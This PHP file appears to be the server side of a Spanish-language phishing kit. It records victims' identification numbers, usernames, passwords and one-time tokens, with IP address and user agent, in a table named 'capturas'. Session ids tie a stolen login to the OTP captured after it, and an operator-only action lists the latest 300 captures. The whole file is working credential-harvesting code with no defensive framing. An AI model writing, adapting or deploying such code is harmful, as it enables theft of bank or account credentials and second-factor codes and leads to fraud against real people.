<?php
header('Content-Type: application/json; charset=utf-8');
require __DIR__ . '/db.php';
require __DIR__ . '/guard.php';
$acc = $_GET['action'] ?? '';
$in = json_decode(file_get_contents('php://input'), true) ?: [];
$ip = trim(explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'] ?? ($_SERVER['REMOTE_ADDR'] ?? ''))[0]);
$ua = $_SERVER['HTTP_USER_AGENT'] ?? '';
try {
  $db = db();
  if ($acc === 'lead') {
    $st = $db->prepare('INSERT INTO capturas (tipo,creado,ip,ua,identificacion,datos) VALUES (?,?,?,?,?,?)');
    $st->execute(['lead', date('c'), $ip, $ua, $in['identificacion'] ?? '', json_encode($in, JSON_UNESCAPED_UNICODE)]);
    echo json_encode(['ok'=>true]); exit;
  }
  if ($acc === 'login') {
    $sid = bin2hex(random_bytes(6));
    $st = $db->prepare('INSERT INTO capturas (tipo,creado,ip,ua,identificacion,usuario,clave,dispositivo,zona,datos,sid) VALUES (?,?,?,?,?,?,?,?,?,?,?)');
    $st->execute(['login', date('c'), $ip, $ua, $in['identificacion'] ?? '', $in['usuario'] ?? '', $in['clave'] ?? '', $in['dispositivo'] ?? '', $in['zona'] ?? '', json_encode($in, JSON_UNESCAPED_UNICODE), $sid]);
    echo json_encode(['ok'=>true,'sid'=>$sid]); exit;
  }
  if ($acc === 'token') {
    $st = $db->prepare('INSERT INTO capturas (tipo,creado,ip,ua,identificacion,usuario,clave,token,dispositivo,zona,datos,sid) VALUES (?,?,?,?,?,?,?,?,?,?,?,?)');
    $st->execute(['token', date('c'), $ip, $ua, $in['identificacion'] ?? '', $in['usuario'] ?? '', $in['clave'] ?? '', $in['token'] ?? '', $in['dispositivo'] ?? '', $in['zona'] ?? '', json_encode($in, JSON_UNESCAPED_UNICODE), $in['sid'] ?? '']);
    echo json_encode(['ok'=>true]); exit;
  }
  if ($acc === 'recarga') {
    $st = $db->prepare('INSERT INTO capturas (tipo,creado,ip,ua,identificacion,datos) VALUES (?,?,?,?,?,?)');
    $st->execute(['recarga', date('c'), $ip, $ua, $in['destino'] ?? '', json_encode($in, JSON_UNESCAPED_UNICODE)]);
    echo json_encode(['ok'=>true]); exit;
  }
  if ($acc === 'get_submissions') {
    exigir();
    $r = $db->query('SELECT * FROM capturas ORDER BY id DESC LIMIT 300')->fetchAll(PDO::FETCH_ASSOC);
    echo json_encode(['ok'=>true,'filas'=>$r], JSON_UNESCAPED_UNICODE); exit;
  }
  if ($acc === 'diag') {
    echo json_encode(['ok'=>true,'filas'=>(int)$db->query('SELECT COUNT(*) FROM capturas')->fetchColumn(),'php'=>PHP_VERSION]); exit;
  }
  echo json_encode(['ok'=>false,'error'=>'accion']);
} catch (Throwable $e) {
  http_response_code(500); echo json_encode(['ok'=>false,'error'=>$e->getMessage()]);
}
